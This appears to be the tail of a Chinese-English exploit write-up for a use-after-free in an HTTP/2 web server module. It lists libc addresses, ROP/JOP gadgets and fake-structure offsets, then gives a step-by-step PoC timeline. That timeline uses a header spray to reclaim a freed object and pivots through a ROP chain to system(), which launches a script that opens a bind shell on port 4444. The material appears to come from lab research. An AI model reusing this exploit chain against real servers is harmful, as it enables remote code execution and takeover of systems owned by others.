libc base                 0x7ffff7cdf000
system                    0x7ffff7d2b490
exit                      0x7ffff7d1d680
JOP 0x13a12c              0x7ffff7e1912c
add rsp,8;ret 0x278d3     0x7ffff7d068d3
ret 0x278d7               0x7ffff7d068d7
pop rdi;ret 0x277e5       0x7ffff7d067e5
pconf allocator mutex     0x5555555f8410
payload copy E            0x5555557da8f4   (最终固定材料镜像; 原始 lab 0x5555557da7d4)
fake request pool         E+0x2e0
fake memnode              E+0x358
fake bucket allocator     E+0x580
fake filter F             E+0x6e0
frec/ROP R                E+0x70c
C2                        E+0x748
command                   E+0x768
```

## 附录 B：时间线（单次 PoC）

```
t=0.0   victim GET /slow.txt (v-pad 3608) -> SUSPENDED, timer 1s
t=0.4   spray GET /index.html (1000 tiling headers)
t=2.0   H2StreamTimeout resets victim stream; queued spray processed;
        header values reclaim the freed baton
t=3.0   client PING wakes the connection worker
t=4.0   timed callback: mutex -> empty brigade DONE -> ap_finalize(E)
        -> fake filter -> JOP/ROP -> system(cmd) -> exit
t=4.x   最终镜像：system("/usr/bin/python3 /opt/poc/shell.py") -> bind shell
        on :4444；PoC 连接并转发 shell。（proof 变体：proof.txt written by
        www-data; process exits）
```
